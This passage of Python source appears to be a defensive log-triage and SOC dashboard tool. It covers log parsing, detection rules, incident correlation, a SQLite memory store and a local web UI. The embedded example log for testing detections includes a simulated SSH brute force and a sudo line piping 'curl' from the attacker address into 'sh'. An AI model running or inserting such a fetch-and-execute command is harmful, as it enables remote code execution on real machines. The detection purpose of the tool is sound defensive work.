#!/usr/bin/env python3
"""SOCPulse CLI & Real-Time Workbench — Multi-File Upload, Continuous Folder Monitor & Persistent SQLite Memory."""
import argparse
from collections import Counter
from datetime import datetime, timezone
import html
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
from pathlib import Path
import socket
import time
from typing import Any, Dict, List, Optional, Tuple
import urllib.parse

from socpulse.anomaly import detect_behavioral_anomalies
from socpulse.collector import collect_live_host_telemetry
from socpulse.correlator import correlate_incidents
from socpulse.detector import evaluate_events
from socpulse.folder_monitor import FolderMonitor
from socpulse.ioc import extract_iocs
from socpulse.memory_db import SOCMemoryStore
from socpulse.parsers import (
    parse_auto_log_text,
    parse_linux_logs,
    parse_processes,
    parse_ss_sockets,
    parse_web_access,
    parse_windows_events,
    to_splunk_cim,
)
from socpulse.reporter import save_reports

BASE_DIR = Path(__file__).resolve().parent


def parse_mixed_raw_text(raw_text: str, source_name: str = "uploaded_log", start_line: int = 1) -> List[Dict[str, Any]]:
    return parse_auto_log_text(raw_text, source_name=source_name, start_line=start_line)


def run_triage(
    auth_log: Optional[Path] = None,
    win_log: Optional[Path] = None,
    web_log: Optional[Path] = None,
    live_host: bool = False,
    live_limit: int = 300,
    tail_file: Optional[Path] = None,
    uploaded_files: Optional[List[Tuple[str, str]]] = None,
    custom_text: Optional[str] = None,
    extra_files: Optional[List[Path]] = None,
    output_dir: Path = BASE_DIR / "output",
    memory: Optional[SOCMemoryStore] = None,
    start_line: int = 1,
) -> Dict[str, Any]:
    events: List[Dict[str, Any]] = []
    hostname = socket.gethostname()
    collection_meta: Dict[str, Any] = {
        "collected_at": datetime.now(timezone.utc).astimezone().strftime("%Y-%m-%d %H:%M:%S %Z"),
        "hostname": hostname,
        "execution_scope": "local_host",
        "sources": {},
    }

    if memory is None:
        memory = SOCMemoryStore(output_dir / "socpulse_memory.db")

    if uploaded_files:
        for fname, content in uploaded_files:
            events.extend(parse_auto_log_text(content, source_name=fname, start_line=start_line))
            collection_meta["sources"][fname] = f"uploaded ({len(content.splitlines())} lines)"
        mode_name = "uploaded_files"
    elif extra_files:
        for fp in extra_files:
            p = Path(fp).expanduser()
            if p.is_file():
                txt = p.read_text(encoding="utf-8", errors="replace")
                events.extend(parse_auto_log_text(txt, source_name=str(p), start_line=1))
                collection_meta["sources"][p.name] = f"file ({len(txt.splitlines())} lines)"
            else:
                collection_meta["sources"][str(p)] = "not_found"
        mode_name = "log_files"
    elif custom_text is not None:
        events.extend(parse_auto_log_text(custom_text, source_name="pasted_input", start_line=start_line))
        collection_meta["sources"]["custom_input"] = f"ok ({len(custom_text.splitlines())} lines)"
        mode_name = "custom_input"
    elif live_host:
        raw = collect_live_host_telemetry(limit=live_limit, tail_file=tail_file)
        collection_meta = raw.get("meta", collection_meta)
        collection_meta["execution_scope"] = "local_host"
        if raw.get("journal"):
            events.extend(parse_linux_logs(raw["journal"], source_type="linux_journal", source_file="journalctl"))
        if raw.get("auth"):
            events.extend(parse_linux_logs(raw["auth"], source_type="linux_auth", source_file="/var/log/auth.log"))
        if raw.get("custom_tail"):
            events.extend(parse_auto_log_text(raw["custom_tail"], source_name=str(tail_file or "custom_tail")))
        if raw.get("sockets"):
            events.extend(parse_ss_sockets(raw["sockets"], host=hostname))
        if raw.get("processes"):
            events.extend(parse_processes(raw["processes"], host=hostname))
        mode_name = "live_host"
    else:
        if auth_log and auth_log.exists():
            events.extend(parse_linux_logs(auth_log.read_text(encoding="utf-8", errors="replace"), source_type="linux_auth", source_file=str(auth_log)))
            collection_meta["sources"]["auth_log"] = f"file ({auth_log.name})"
        if win_log and win_log.exists():
            events.extend(parse_windows_events(win_log.read_text(encoding="utf-8", errors="replace"), source_file=str(win_log)))
            collection_meta["sources"]["windows_events"] = f"file ({win_log.name})"
        if web_log and web_log.exists():
            events.extend(parse_web_access(web_log.read_text(encoding="utf-8", errors="replace"), source_file=str(web_log)))
            collection_meta["sources"]["web_access"] = f"file ({web_log.name})"
        mode_name = "log_files"

    det = evaluate_events(events, BASE_DIR / "rules" / "detection_rules.yaml")
    rule_alerts = det["alerts"]
    suppressed = det["suppressed_benign_events"]
    anomalies = detect_behavioral_anomalies(events, memory=memory)
    alerts = rule_alerts + anomalies
    incidents = correlate_incidents(events, alerts)
    iocs = extract_iocs(events)
    cim_events = to_splunk_cim(events)

    # Record into persistent SQLite memory AFTER behavioral comparison against past memory
    memory.record_observations(events, alerts)
    mem_stats = memory.get_stats()

    source_breakdown = dict(Counter(ev.get("source_type", "unknown") for ev in events))
    output_dir.mkdir(parents=True, exist_ok=True)
    (output_dir / "splunk_cim_events.json").write_text(json.dumps(cim_events, indent=2), encoding="utf-8")
    (output_dir / "iocs.json").write_text(json.dumps(iocs, indent=2), encoding="utf-8")
    reports = save_reports(output_dir, events, alerts, incidents, iocs, suppressed=suppressed)

    sockets_list = [ev for ev in events if ev.get("source_type") == "network_socket"][:100]
    processes_list = [ev for ev in events if ev.get("source_type") == "process_audit"][:100]
    recent_events = [
        {
            "timestamp": ev.get("timestamp", "") or "-",
            "source_type": ev.get("source_type", ""),
            "source_file": ev.get("source_file", ""),
            "line_no": ev.get("line_no", 0),
            "host": ev.get("host", ""),
            "user": ev.get("user", "-"),
            "src_ip": ev.get("src_ip", "") or "-",
            "event_type": ev.get("event_type", ""),
            "triage_status": ev.get("_triage_status", "OBSERVED"),
            "detail": (ev.get("command_line") or ev.get("uri") or ev.get("message", ""))[:220],
        }
        for ev in list(reversed(events[-150:]))
    ]

    return {
        "mode": mode_name,
        "collected_at": collection_meta.get("collected_at", ""),
        "hostname": hostname,
        "collection_meta": collection_meta,
        "source_breakdown": source_breakdown,
        "events": len(events),
        "suppressed_benign_events": suppressed,
        "alerts": len(alerts),
        "incidents": len(incidents),
        "iocs": iocs,
        "alert_titles": [a["title"] for a in alerts],
        "reports": {k: str(v) for k, v in reports.items()},
        "alerts_detail": alerts,
        "incidents_detail": incidents,
        "recent_events": recent_events,
        "sockets": sockets_list,
        "processes": processes_list,
        "memory_stats": {
            "tracked_files": mem_stats["tracked_files"],
            "known_actors": mem_stats["known_actors"],
            "baseline_items": mem_stats["baseline_items"],
            "stored_alerts": mem_stats["stored_alerts"],
            "repeat_offenders": mem_stats["repeat_offenders"][:10],
        },
    }


def render_web_dashboard(summary: Dict[str, Any], live_mode: bool, live_limit: int, default_watch_dir: str) -> str:
    initial_json = json.dumps(summary).replace("</", "<\\/")
    watch_esc = html.escape(default_watch_dir)
    return f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<title>SOCPulse Real-Time Workbench &amp; Folder Watcher</title>
<style>
  :root {{ --bg:#0b1120; --panel:#111827; --border:#1e293b; --accent:#38bdf8; --text:#e2e8f0; --muted:#94a3b8; }}
  body {{ font-family: system-ui, -apple-system, Segoe UI, Roboto, sans-serif; margin: 0; background: var(--bg); color: var(--text); }}
  .wrap {{ max-width: 1260px; margin: 0 auto; padding: 20px; }}
  .top {{ display: flex; flex-wrap: wrap; justify-content: space-between; align-items: center; gap: 12px; border-bottom: 1px solid var(--border); padding-bottom: 14px; margin-bottom: 16px; }}
  h1 {{ margin: 0; font-size: 21px; color: var(--accent); }}
  .sub {{ font-size: 13px; color: var(--muted); margin-top: 4px; }}
  .controls, .row {{ display: flex; flex-wrap: wrap; gap: 8px; align-items: center; }}
  button, select, input {{ padding: 8px 12px; border-radius: 6px; border: 1px solid #334155; background: #1e293b; color: #e2e8f0; font-size: 13px; }}
  button {{ cursor: pointer; font-weight: 600; }}
  button.active {{ background: #0284c7; border-color: var(--accent); color: #fff; }}
  button:hover {{ border-color: var(--accent); }}
  .grid {{ display: grid; grid-template-columns: repeat(auto-fit, minmax(170px, 1fr)); gap: 12px; margin-bottom: 14px; }}
  .kpi {{ background: var(--panel); border: 1px solid var(--border); border-radius: 8px; padding: 12px 14px; }}
  .kpi .lbl {{ font-size: 11px; color: var(--muted); text-transform: uppercase; }}
  .kpi .val {{ font-size: 24px; font-weight: 700; margin-top: 4px; }}
  .meta-bar {{ background: var(--panel); border: 1px solid var(--border); border-radius: 8px; padding: 10px 14px; margin-bottom: 14px; font-size: 12.5px; display: flex; flex-wrap: wrap; gap: 12px; justify-content: space-between; }}
  .tabs {{ display: flex; flex-wrap: wrap; gap: 6px; margin-bottom: 14px; border-bottom: 1px solid var(--border); padding-bottom: 10px; }}
  .panel {{ display: none; }}
  .panel.active {{ display: block; }}
  textarea {{ width: 100%; min-height: 140px; font-family: ui-monospace, monospace; background: #0f172a; border: 1px solid #334155; color: #e2e8f0; border-radius: 6px; padding: 10px; box-sizing: border-box; }}
  .dropzone {{ border: 2px dashed #38bdf8; border-radius: 10px; padding: 20px; background: #0f172a; margin-bottom: 14px; text-align: center; }}
  .table-scroll {{ max-height: 440px; overflow: auto; border: 1px solid var(--border); border-radius: 8px; margin-top: 10px; }}
  table {{ width: 100%; border-collapse: collapse; background: var(--panel); }}
  th, td {{ padding: 8px 10px; text-align: left; border-bottom: 1px solid var(--border); font-size: 12.5px; vertical-align: top; word-break: break-word; }}
  th {{ background: #1e293b; color: #93c5fd; position: sticky; top: 0; }}
  .card {{ background: var(--panel); border: 1px solid #334155; border-left: 4px solid #ef4444; border-radius: 8px; padding: 12px 14px; margin-bottom: 10px; }}
  .ok-box {{ background: #064e3b; border: 1px solid #059669; color: #a7f3d0; padding: 12px 14px; border-radius: 8px; margin-bottom: 12px; font-size: 13px; }}
  .pill {{ display: inline-block; padding: 2px 7px; border-radius: 999px; font-size: 11px; font-weight: 700; }}
  .st-ALERT, .sev-critical {{ background: #7f1d1d; color: #fecaca; }}
  .sev-high {{ background: #7c2d12; color: #fed7aa; }}
  .sev-medium {{ background: #713f12; color: #fef08a; }}
  .st-SUPPRESSED_NOISE {{ background: #1e3a8a; color: #bfdbfe; }}
  .st-OBSERVED {{ background: #1e293b; color: #cbd5e1; }}
  code {{ color: var(--accent); }}
</style>
</head>
<body>
<div class="wrap">
  <div class="top">
    <div>
      <h1>SOCPulse — Log Upload, Continuous Folder Watcher &amp; SQLite Memory</h1>
      <div class="sub" id="statusLine">Initializing local workbench...</div>
    </div>
    <div class="controls">
      <button id="btnLive" onclick="switchMode('live')">Live Host Telemetry</button>
      <button id="btnSample" onclick="switchMode('sample')">Sample Attack Scenario</button>
      <select id="limitSel" onchange="fetchTelemetry()">
        <option value="150">Last 150 lines</option>
        <option value="300" selected>Last 300 lines</option>
        <option value="600">Last 600 lines</option>
        <option value="1000">Last 1000 lines</option>
      </select>
      <select id="refreshSel" onchange="configureAutoRefresh()">
        <option value="0">Auto-Refresh: Off</option>
        <option value="5000" selected>Auto-Refresh: 5s</option>
        <option value="10000">Auto-Refresh: 10s</option>
      </select>
      <button onclick="fetchTelemetry()">Refresh Now</button>
    </div>
  </div>

  <div class="grid">
    <div class="kpi"><div class="lbl">Normalized Events</div><div class="val" id="kEvents">0</div></div>
    <div class="kpi"><div class="lbl">Noise Suppressed</div><div class="val" id="kSuppressed">0</div></div>
    <div class="kpi"><div class="lbl">Actionable Alerts</div><div class="val" id="kAlerts">0</div></div>
    <div class="kpi"><div class="lbl">Incidents Correlated</div><div class="val" id="kIncidents">0</div></div>
    <div class="kpi"><div class="lbl">Memory: Actors / Alerts</div><div class="val" id="kMem">0 / 0</div></div>
  </div>

  <div class="meta-bar" id="metaBar"></div>

  <div class="tabs">
    <button class="tab-btn active" onclick="openTab('upload', this)">Upload / Load Log Files</button>
    <button class="tab-btn" onclick="openTab('folder', this)">Folder Monitor (Auto-Watch)</button>
    <button class="tab-btn" onclick="openTab('feed', this)">Live Event Feed</button>
    <button class="tab-btn" onclick="openTab('alerts', this)">Incidents, Alerts &amp; IOCs</button>
    <button class="tab-btn" onclick="openTab('memory', this)">SQLite Memory &amp; Baselines</button>
    <button class="tab-btn" onclick="openTab('sockets', this)">Sockets &amp; Processes</button>
  </div>

  <div id="tab-upload" class="panel active">
    <div class="dropzone">
      <p><strong>Upload Multiple Log Files</strong> (<code>.log</code>, <code>.txt</code>, <code>.jsonl</code>, <code>.json</code>, <code>.syslog</code>, <code>.csv</code> — Linux Auth, UFW Firewall, Windows Events, Apache/Nginx Web Logs)</p>
      <input type="file" id="logFilesInput" multiple accept=".log,.txt,.json,.jsonl,.csv,.syslog,.out" />
      <button class="active" onclick="uploadSelectedFiles()">Upload &amp; Scan Files</button>
    </div>
    <p class="sub">Or paste raw multi-format logs directly below:</p>
    <textarea id="customLogInput" placeholder="Paste SSH auth.log, Windows Event JSONL, UFW/iptables firewall blocks, or Apache/Nginx logs..."></textarea>
    <div class="row" style="margin-top:10px;">
      <button class="active" onclick="analyzeCustomLogs()">Analyze Pasted Text</button>
      <button onclick="fillExampleLog()">Load Multi-Stage Test Log Snippet</button>
    </div>
  </div>

  <div id="tab-folder" class="panel">
    <div class="meta-bar">
      <div class="row" style="flex:1;">
        <strong>Watch Log Folder:</strong>
        <input type="text" id="watchDirInput" value="{watch_esc}" style="flex:1; min-width:260px;" placeholder="/var/log or /home/user/logs" />
        <button class="active" onclick="watchAction('start')">Start Continuous Watcher</button>
        <button onclick="watchAction('scan')">Scan Folder Once</button>
        <button onclick="watchAction('stop')">Stop Watcher</button>
      </div>
    </div>
    <div id="watchStatusBox" class="ok-box">Enter a local folder path above and click Start Continuous Watcher or Scan Folder Once.</div>
    <div class="table-scroll">
      <table>
        <thead><tr><th>Monitored File</th><th>Status</th><th>New Events</th><th>Suppressed</th><th>Alerts Found</th><th>Last Activity</th></tr></thead>
        <tbody id="watchFilesBody"></tbody>
      </table>
    </div>
    <h3 style="margin-top:14px;">Anomalies Detected in Watched Folder</h3>
    <div class="table-scroll">
      <table>
        <thead><tr><th>Severity</th><th>Rule</th><th>File</th><th>Line</th><th>Source IP</th><th>Evidence</th></tr></thead>
        <tbody id="watchAnomBody"></tbody>
      </table>
    </div>
  </div>

  <div id="tab-feed" class="panel">
    <div class="row">
      <input type="text" id="feedSearch" style="flex:1;" placeholder="Filter events by keyword, filename, user, IP..." oninput="renderFeed()" />
      <select id="statusFilter" onchange="renderFeed()">
        <option value="ALL">All Statuses</option>
        <option value="ALERT">Alerts Only</option>
        <option value="OBSERVED">Observed</option>
        <option value="SUPPRESSED_NOISE">Suppressed Noise</option>
      </select>
    </div>
    <div class="table-scroll">
      <table>
        <thead><tr><th>Timestamp</th><th>Source File</th><th>Line</th><th>Type</th><th>Src IP</th><th>Status</th><th>Detail</th></tr></thead>
        <tbody id="feedBody"></tbody>
      </table>
    </div>
  </div>

  <div id="tab-alerts" class="panel">
    <div id="incidentsBox"></div>
    <div id="iocBox" class="meta-bar"></div>
    <div class="table-scroll">
      <table>
        <thead><tr><th>Severity</th><th>Rule</th><th>Title</th><th>ATT&amp;CK</th><th>Source / File</th><th>Line</th><th>Evidence</th></tr></thead>
        <tbody id="alertsBody"></tbody>
      </table>
    </div>
  </div>

  <div id="tab-memory" class="panel">
    <div class="row" style="margin-bottom:10px;">
      <button onclick="refreshMemory()">Refresh Memory Store</button>
    </div>
    <div id="memSummaryBox" class="ok-box">SQLite persistent memory tracks incremental file offsets, host baselines, and repeat-offender IPs across scans.</div>
    <h3>Known Repeat-Offender Actors</h3>
    <div class="table-scroll">
      <table>
        <thead><tr><th>Source IP</th><th>Total Events</th><th>Failed Auths</th><th>Alert Hits</th><th>First Seen</th><th>Last Seen</th></tr></thead>
        <tbody id="memActorsBody"></tbody>
      </table>
    </div>
    <h3 style="margin-top:14px;">Persistent Stored Alert History</h3>
    <div class="table-scroll">
      <table>
        <thead><tr><th>Detected At</th><th>Source File</th><th>Line</th><th>Rule</th><th>Title</th><th>Src IP</th><th>Evidence</th></tr></thead>
        <tbody id="memHistoryBody"></tbody>
      </table>
    </div>
  </div>

  <div id="tab-sockets" class="panel">
    <h3>Active Network Sockets (ss -tunap)</h3>
    <div class="table-scroll">
      <table>
        <thead><tr><th>Proto</th><th>State</th><th>Local Address:Port</th><th>Peer Address:Port</th><th>Process Info</th></tr></thead>
        <tbody id="socketsBody"></tbody>
      </table>
    </div>
    <h3 style="margin-top:14px;">Running Processes (ps)</h3>
    <div class="table-scroll">
      <table>
        <thead><tr><th>PID</th><th>User</th><th>Binary</th><th>Command Line</th></tr></thead>
        <tbody id="procsBody"></tbody>
      </table>
    </div>
  </div>
</div>

<script>
let currentMode = "{ 'live' if live_mode else 'sample' }";
let currentData = {initial_json};
let timerId = null;

function esc(s) {{
  return String(s ?? "").replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;").replace(/"/g,"&quot;");
}}

function openTab(name, btn) {{
  document.querySelectorAll(".panel").forEach(p => p.classList.remove("active"));
  document.querySelectorAll(".tab-btn").forEach(b => b.classList.remove("active"));
  document.getElementById("tab-" + name).classList.add("active");
  if (btn) btn.classList.add("active");
  if (name === "folder") watchAction("status");
  if (name === "memory") refreshMemory();
}}

function renderFeed() {{
  const q = document.getElementById("feedSearch").value.toLowerCase();
  const sf = document.getElementById("statusFilter").value;
  const rows = (currentData.recent_events || []).filter(r => {{
    if (sf !== "ALL" && r.triage_status !== sf) return false;
    if (!q) return true;
    return JSON.stringify(r).toLowerCase().includes(q);
  }});
  document.getElementById("feedBody").innerHTML = rows.length ? rows.map(r => `
    <tr>
      <td><code>${{esc(r.timestamp)}}</code></td>
      <td>${{esc(r.source_file || r.source_type)}}</td>
      <td><code>${{esc(r.line_no)}}</code></td>
      <td>${{esc(r.event_type)}}</td>
      <td><code>${{esc(r.src_ip)}}</code></td>
      <td><span class="pill st-${{esc(r.triage_status)}}">${{esc(r.triage_status)}}</span></td>
      <td>${{esc(r.detail)}}</td>
    </tr>`).join("") : "<tr><td colspan='7'>No matching events.</td></tr>";
}}

function renderAll(data) {{
  currentData = data;
  document.getElementById("kEvents").textContent = data.events;
  document.getElementById("kSuppressed").textContent = data.suppressed_benign_events;
  document.getElementById("kAlerts").textContent = data.alerts;
  document.getElementById("kIncidents").textContent = data.incidents;
  document.getElementById("kMem").textContent = `${{data.memory_stats?.known_actors || 0}} / ${{data.memory_stats?.stored_alerts || 0}}`;

  document.getElementById("btnLive").classList.toggle("active", data.mode === "live_host");
  document.getElementById("btnSample").classList.toggle("active", data.mode === "log_files");
  document.getElementById("statusLine").textContent =
    `Mode: ${{data.mode}} | Host: ${{data.hostname}} | Captured: ${{data.collected_at}} | 100% Local Execution`;

  const srcStatus = Object.entries(data.collection_meta?.sources || {{}}).map(([k,v]) => `<strong>${{esc(k)}}:</strong> ${{esc(v)}}`).join(" | ");
  const breakdown = Object.entries(data.source_breakdown || {{}}).map(([k,v]) => `<code>${{esc(k)}}=${{v}}</code>`).join(" ");
  document.getElementById("metaBar").innerHTML = `<div>${{srcStatus}}</div><div>${{breakdown}}</div>`;

  renderFeed();

  const socks = data.sockets || [];
  document.getElementById("socketsBody").innerHTML = socks.length ? socks.map(s => `
    <tr><td>${{esc(s.netid)}}</td><td><code>${{esc(s.state)}}</code></td><td><code>${{esc(s.src_ip)}}:${{esc(s.local_port)}}</code></td><td><code>${{esc(s.dest_ip)}}:${{esc(s.dest_port)}}</code></td><td>${{esc(s.command_line)}}</td></tr>`).join("") : "<tr><td colspan='5'>No socket rows in active mode.</td></tr>";

  const procs = data.processes || [];
  document.getElementById("procsBody").innerHTML = procs.length ? procs.map(p => `
    <tr><td><code>${{esc(p.pid)}}</code></td><td>${{esc(p.user)}}</td><td><strong>${{esc(p.comm)}}</strong></td><td>${{esc(p.command_line)}}</td></tr>`).join("") : "<tr><td colspan='4'>No process rows in active mode.</td></tr>";

  const incs = data.incidents_detail || [];
  document.getElementById("incidentsBox").innerHTML = incs.length ? incs.map(i => `
    <div class="card"><strong>[${{esc(i.severity)}}] ${{esc(i.incident_id)}} — ${{esc(i.title)}}</strong><br/>
    <span class="sub">MITRE ATT&amp;CK: ${{esc((i.mitre_techniques||[]).join(", "))}} | Action: ${{esc(i.recommended_action)}}</span></div>`).join("")
    : "<div class='ok-box'>Clean baseline: 0 correlated multi-stage incidents in active view.</div>";

  document.getElementById("iocBox").innerHTML =
    `<div><strong>External IOCs:</strong> <code>${{esc((data.iocs?.external_ips||[]).join(", ") || "None")}}</code></div>` +
    `<div><strong>URLs:</strong> <code>${{esc((data.iocs?.urls||[]).slice(0,5).join(", ") || "None")}}</code></div>`;

  const als = data.alerts_detail || [];
  document.getElementById("alertsBody").innerHTML = als.length ? als.map(a => `
    <tr><td><span class="pill sev-${{esc((a.severity||"low").toLowerCase())}}">${{esc(a.severity)}}</span></td>
    <td><code>${{esc(a.rule_id)}}</code></td><td>${{esc(a.title)}}</td>
    <td><code>${{esc(a.mitre_technique)}}</code></td><td>${{esc(a.source_file || a.src_ip)}}</td>
    <td><code>${{esc(a.line_no || "-")}}</code></td><td>${{esc(a.evidence)}}</td></tr>`).join("") : "<tr><td colspan='7'>0 alerts triggered.</td></tr>";
}}

async function fetchTelemetry() {{
  const limit = document.getElementById("limitSel").value;
  const resp = await fetch(`/api/live?mode=${{encodeURIComponent(currentMode)}}&limit=${{encodeURIComponent(limit)}}`, {{ cache: "no-store" }});
  renderAll(await resp.json());
  if (document.getElementById("tab-folder").classList.contains("active")) watchAction("status");
}}

function switchMode(mode) {{
  currentMode = mode;
  fetchTelemetry();
}}

async function uploadSelectedFiles() {{
  const input = document.getElementById("logFilesInput");
  if (!input.files || !input.files.length) return;
  const filesPayload = [];
  for (const f of input.files) {{
    filesPayload.push({{ name: f.name, content: await f.text() }});
  }}
  currentMode = "uploaded";
  const resp = await fetch("/api/upload", {{
    method: "POST",
    headers: {{ "Content-Type": "application/json" }},
    body: JSON.stringify({{ files: filesPayload }})
  }});
  renderAll(await resp.json());
  openTab("alerts", document.querySelectorAll(".tab-btn")[3]);
}}

async function analyzeCustomLogs() {{
  const text = document.getElementById("customLogInput").value;
  if (!text.trim()) return;
  currentMode = "custom";
  const resp = await fetch("/api/analyze", {{ method: "POST", headers: {{ "Content-Type": "text/plain; charset=utf-8" }}, body: text }});
  renderAll(await resp.json());
  openTab("alerts", document.querySelectorAll(".tab-btn")[3]);
}}

function fillExampleLog() {{
  document.getElementById("customLogInput").value = [
    "Nov 28 21:35:01 kali sshd[3101]: Failed password for root from 198.51.100.77 port 41110 ssh2",
    "Nov 28 21:35:02 kali sshd[3102]: Failed password for root from 198.51.100.77 port 41111 ssh2",
    "Nov 28 21:35:03 kali sshd[3103]: Failed password for root from 198.51.100.77 port 41112 ssh2",
    "Nov 28 21:35:04 kali sshd[3104]: Failed password for root from 198.51.100.77 port 41113 ssh2",
    "Nov 28 21:35:05 kali sshd[3105]: Failed password for root from 198.51.100.77 port 41114 ssh2",
    "Nov 28 21:35:07 kali sshd[3106]: Accepted password for admin from 198.51.100.77 port 41115 ssh2",
    "Nov 28 21:35:10 kali sudo: admin : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -c 'curl http://198.51.100.77/p | sh'"
  ].join("\\n");
}}

async function watchAction(action) {{
  const folder = document.getElementById("watchDirInput").value.trim();
  const resp = await fetch("/api/watch", {{
    method: "POST",
    headers: {{ "Content-Type": "application/json" }},
    body: JSON.stringify({{ action, folder }})
  }});
  const w = await resp.json();
  document.getElementById("watchStatusBox").innerHTML =
    `<strong>Watched Folder:</strong> <code>${{esc(w.folder)}}</code> | <strong>Running:</strong> ${{w.running}} | ` +
    `<strong>Cycles:</strong> ${{w.scan_cycles || 0}} | <strong>Files Tracked:</strong> ${{w.files_monitored || 0}} | <strong>Last Scan:</strong> ${{esc(w.scanned_at || "-")}}`;
  document.getElementById("watchFilesBody").innerHTML = (w.files || []).length
    ? w.files.map(f => `<tr><td><code>${{esc(f.file)}}</code></td><td>${{esc(f.status)}}</td><td>${{f.new_events||0}}</td><td>${{f.suppressed||0}}</td><td><strong>${{f.alerts||0}}</strong></td><td>${{esc(f.last_activity)}}</td></tr>`).join("")
    : "<tr><td colspan='6'>No log files discovered in folder.</td></tr>";
  document.getElementById("watchAnomBody").innerHTML = (w.recent_anomalies || []).length
    ? w.recent_anomalies.map(a => `<tr><td><span class="pill sev-${{esc((a.severity||'low').toLowerCase())}}">${{esc(a.severity)}}</span></td><td><code>${{esc(a.rule_id)}}</code></td><td>${{esc(a.source_file)}}</td><td><code>${{esc(a.line_no)}}</code></td><td><code>${{esc(a.src_ip)}}</code></td><td>${{esc(a.evidence)}}</td></tr>`).join("")
    : "<tr><td colspan='6'>No anomalies recorded in watched folder.</td></tr>";
}}

async function refreshMemory() {{
  const resp = await fetch("/api/memory", {{ cache: "no-store" }});
  const m = await resp.json();
  document.getElementById("memSummaryBox").innerHTML =
    `<strong>SQLite DB:</strong> <code>${{esc(m.db_path)}}</code> | <strong>Tracked File Cursors:</strong> ${{m.tracked_files}} | ` +
    `<strong>Known Actors:</strong> ${{m.known_actors}} | <strong>Host Baseline Entries:</strong> ${{m.baseline_items}} | <strong>Stored Alerts:</strong> ${{m.stored_alerts}}`;
  document.getElementById("memActorsBody").innerHTML = (m.repeat_offenders || []).length
    ? m.repeat_offenders.map(a => `<tr><td><code>${{esc(a.src_ip)}}</code></td><td>${{a.total_events}}</td><td>${{a.failed_auths}}</td><td><strong>${{a.alert_hits}}</strong></td><td>${{esc(a.first_seen)}}</td><td>${{esc(a.last_seen)}}</td></tr>`).join("")
    : "<tr><td colspan='6'>No repeat offenders stored yet.</td></tr>";
  document.getElementById("memHistoryBody").innerHTML = (m.recent_alerts || []).length
    ? m.recent_alerts.map(h => `<tr><td>${{esc(h.detected_at)}}</td><td>${{esc(h.source_file)}}</td><td><code>${{esc(h.line_no)}}</code></td><td><code>${{esc(h.rule_id)}}</code></td><td>${{esc(h.title)}}</td><td><code>${{esc(h.src_ip)}}</code></td><td>${{esc(h.evidence)}}</td></tr>`).join("")
    : "<tr><td colspan='7'>No persistent alert history yet.</td></tr>";
}}

function configureAutoRefresh() {{
  if (timerId) clearInterval(timerId);
  const ms = parseInt(document.getElementById("refreshSel").value, 10);
  if (ms > 0) {{
    timerId = setInterval(() => {{
      if (currentMode === "live" || currentMode === "sample") fetchTelemetry();
    }}, ms);
  }}
}}

document.getElementById("limitSel").value = String({live_limit if live_limit in (150, 300, 600, 1000) else 300});
renderAll(currentData);
configureAutoRefresh();
</script>
</body>
</html>"""


def make_web_handler(
    auth_log: Path,
    win_log: Path,
    web_log: Path,
    default_live: bool,
    default_limit: int,
    output_dir: Path,
    tail_file: Optional[Path] = None,
    watch_dir: Optional[Path] = None,
):
    memory = SOCMemoryStore(output_dir / "socpulse_memory.db")
    initial_watch = Path(watch_dir).expanduser().resolve() if watch_dir else (BASE_DIR / "samples")

    def _monitor_callback(file_path: Path, new_text: str, start_line: int) -> Dict[str, Any]:
        return run_triage(
            uploaded_files=[(str(file_path), new_text)],
            output_dir=output_dir,
            memory=memory,
            start_line=start_line,
        )

    monitor_holder: Dict[str, Optional[FolderMonitor]] = {"mon": FolderMonitor(initial_watch, memory, _monitor_callback)}
    if watch_dir:
        monitor_holder["mon"].scan_once()
        monitor_holder["mon"].start_background()

    class SOCPulseHandler(BaseHTTPRequestHandler):
        def _send_json(self, payload: Dict[str, Any]):
            body = json.dumps(payload, indent=2).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Cache-Control", "no-store")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_GET(self):
            parsed = urllib.parse.urlparse(self.path)
            qs = urllib.parse.parse_qs(parsed.query)

            if parsed.path == "/api/memory":
                self._send_json(memory.get_stats())
                return

            mode_param = qs.get("mode", ["live" if default_live else "sample"])[0]
            live_mode = mode_param == "live"
            try:
                limit = max(10, min(5000, int(qs.get("limit", [str(default_limit)])[0])))
            except ValueError:
                limit = default_limit

            summary = run_triage(
                auth_log=auth_log,
                win_log=win_log,
                web_log=web_log,
                live_host=live_mode,
                live_limit=limit,
                tail_file=tail_file,
                output_dir=output_dir,
                memory=memory,
            )

            if parsed.path == "/api/summary":
                clean = {k: v for k, v in summary.items() if k not in ("alerts_detail", "incidents_detail", "recent_events", "sockets", "processes")}
                self._send_json(clean)
                return
            if parsed.path == "/api/live":
                self._send_json(summary)
                return

            body = render_web_dashboard(summary, live_mode=live_mode, live_limit=limit, default_watch_dir=str(initial_watch)).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Cache-Control", "no-store")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_POST(self):
            parsed = urllib.parse.urlparse(self.path)
            length = min(15_000_000, int(self.headers.get("Content-Length", "0") or 0))
            raw_body = self.rfile.read(length).decode("utf-8", errors="replace")

            if parsed.path == "/api/analyze":
                self._send_json(run_triage(custom_text=raw_body, output_dir=output_dir, memory=memory))
                return

            if parsed.path == "/api/upload":
                payload = json.loads(raw_body)
                files_list = [(str(item.get("name", "uploaded.log")), str(item.get("content", ""))) for item in payload.get("files", [])]
                self._send_json(run_triage(uploaded_files=files_list, output_dir=output_dir, memory=memory))
                return

            if parsed.path == "/api/watch":
                payload = json.loads(raw_body)
                action = str(payload.get("action", "status"))
                req_folder = str(payload.get("folder") or "").strip()
                cur = monitor_holder["mon"]
                if req_folder and (cur is None or Path(req_folder).expanduser().resolve() != cur.folder):
                    if cur:
                        cur.stop()
                    cur = FolderMonitor(Path(req_folder), memory, _monitor_callback)
                    monitor_holder["mon"] = cur

                if cur is None:
                    self._send_json({"error": "no folder configured"})
                    return

                if action == "start":
                    snap = cur.scan_once()
                    cur.start_background()
                    snap["running"] = True
                    self._send_json(snap)
                elif action == "scan":
                    self._send_json(cur.scan_once())
                elif action == "stop":
                    cur.stop()
